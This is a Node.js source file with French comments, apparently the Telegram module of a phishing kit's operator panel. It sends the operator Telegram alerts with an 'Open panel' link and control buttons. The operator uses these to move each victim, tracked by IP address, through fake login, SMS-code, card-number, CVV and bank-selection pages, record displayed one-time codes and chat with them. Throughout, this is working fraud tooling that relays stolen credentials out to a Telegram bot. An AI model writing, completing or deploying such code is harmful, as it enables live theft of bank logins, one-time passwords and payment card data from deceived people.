'use strict';
/**
 * lib/tg.js — notifications Telegram + webhook
 * ---------------------------------------------
 * Sortant : sendMessage (bouton « Open panel », boutons de contrôle).
 * Entrant  : /tg/webhook/<secret> reçoit les commandes de l'opérateur et
 *            les appuis de boutons (callback_query) qui écrivent la file
 *            de commandes du tunnel (users/<ip>.txt).
 */
const fs = require('fs');
const cfg = require('./config');
const store = require('./store');
const urls = require('./urls');
const util = require('./util');

const API = (method) => `https://api.telegram.org/bot${cfg.tgToken}/${method}`;

function log(line) {
  try { fs.appendFileSync(cfg.tgLog, new Date().toISOString() + ' ' + line.slice(0, 600) + '\n'); } catch {}
}

async function api(method, payload) {
  if (!cfg.tgVia) return null;
  try {
    const res = await fetch(API(method), {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(payload),
    });
    const body = await res.text();
    log(body);
    try { return JSON.parse(body); } catch { return null; }
  } catch (e) {
    log('erreur ' + method + ' : ' + e.message);
    return null;
  }
}

const openPanelButton = (url) => ({ inline_keyboard: [[{ text: '🔓 Open panel', url }]] });

/** envoi simple (HTML) */
const send = (text, markup) => api('sendMessage', {
  chat_id: cfg.tgChatId,
  text,
  parse_mode: 'HTML',
  disable_web_page_preview: true,
  ...(markup ? { reply_markup: markup } : {}),
});

/** notification standard d'étape : message + bouton panneau */
function notify(req, message, ip) {
  const panel = urls.panelLink(req, ip);
  return send(message + '\n<a href="' + panel + '">Open panel</a>\n' + panel, openPanelButton(panel));
}

/** boutons de contrôle d'un visiteur (callback_data = to:<ip>:<étape>) */
function controlKeyboard(req, ip) {
  const row = (items) => items.map(([step, label]) => ({ text: label, callback_data: 'to:' + ip + ':' + step }));
  return {
    inline_keyboard: [
      row([['phone', '📱 OK'], ['badphone', '📵 err'], ['log', '🔑 LOGIN'], ['badlog', '🚫 log err']]),
      row([['sign', '✍️ SIGN'], ['badsign', '❌ sign err'], ['m1', '1️⃣ M1'], ['m2', '2️⃣ M2']]),
      row([['m3', '3️⃣ M3'], ['sms', '💬 SMS'], ['cc', '💳 CC'], ['ccvv', '💳 CVV']]),
      row([['success', '✅ Success'], ['loading', '⏳ Loading'], ['banks', '🏦 Banks']]),
      [{ text: '🔓 Open panel', url: urls.panelLink(req, ip) }],
    ],
  };
}

/** notification de saisie avec les boutons de contrôle */
function notifyWithControls(req, message, ip) {
  send(message + '\n<a href="' + urls.panelLink(req, ip) + '">Open panel</a>', controlKeyboard(req, ip));
}

/* ─── file de commandes ─────────────────────────────────────────── */
/** pousse une étape au visiteur (goto = étape#|#erreur#|#t0#|#t1)
 *  → { ok, queued } : la file dit si elle a accepté l'écriture */
async function pushStep(ip, step, error = '', t0 = '', t1 = '', origin) {
  const payload = [step, error, t0, t1].join('#|#');
  return store.setGoto(ip, payload, origin);
}

const helpText = [
  '<b>Commandes</b>',
  '/list — 10 derniers dossiers',
  '/panel &lt;ip&gt; — boutons de contrôle',
  '/to &lt;ip&gt; &lt;étape&gt; — envoyer une étape (phone, log, sms, cc, m3, sign, success…)',
  '/code &lt;ip&gt; &lt;code1&gt; [code2] [numéro] — enregistre le code affiché',
  '/sms &lt;ip&gt; &lt;code&gt; — pousse une demande de code SMS',
  '/link &lt;ip&gt; — lien direct du dossier',
  '/chat &lt;ip&gt; &lt;texte&gt; — message au mini-chat visiteur',
  '/ok &lt;ip&gt; — page de succès',
].join('\n');

module.exports = {
  send, notify, notifyWithControls, controlKeyboard, pushStep,
  api, log, openPanelButton, helpText, urls,
};

